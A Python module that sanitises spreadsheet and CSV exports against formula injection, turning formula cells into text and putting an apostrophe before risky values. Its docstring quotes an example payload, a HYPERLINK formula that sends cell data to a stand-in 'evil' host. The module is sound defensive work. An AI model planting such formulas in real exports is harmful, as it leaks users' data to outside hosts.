"""Exports never carry a formula someone typed into a name, reason or note.

A cell such as  =HYPERLINK("http://evil/?"&A2,"click")  runs when the file is opened in
Excel. The app itself writes no formulas, so every formula cell in an export came from data:
it is stored as plain text instead. CSV cells starting with = + - @ (and not a number) get a
leading apostrophe, which spreadsheet programs show as text.
"""

from __future__ import annotations

import re
from typing import Any, Iterable

_RISKY_START = ("=", "+", "-", "@", "\t", "\r")
_NUMBER = re.compile(r"^[+-]?\d+(?:[.,]\d+)*(?:[eE][+-]?\d+)?%?$")


def neutralize_workbook(workbook: Any) -> Any:
    for sheet in getattr(workbook, "worksheets", []):
        for row in sheet.iter_rows():
            for cell in row:
                if getattr(cell, "data_type", None) == "f" or (isinstance(cell.value, str) and cell.value.startswith("=")):
                    text = str(cell.value)
                    cell.value = text
                    cell.data_type = "s"
    return workbook


def safe_csv_value(value: Any) -> Any:
    if isinstance(value, str) and value.startswith(_RISKY_START) and not _NUMBER.match(value.strip()):
        return "'" + value
    return value


def safe_csv_row(row: Iterable[Any]) -> list[Any]:
    return [safe_csv_value(value) for value in row]


def safe_csv_dict(row: dict[str, Any]) -> dict[str, Any]:
    return {key: safe_csv_value(value) for key, value in row.items()}
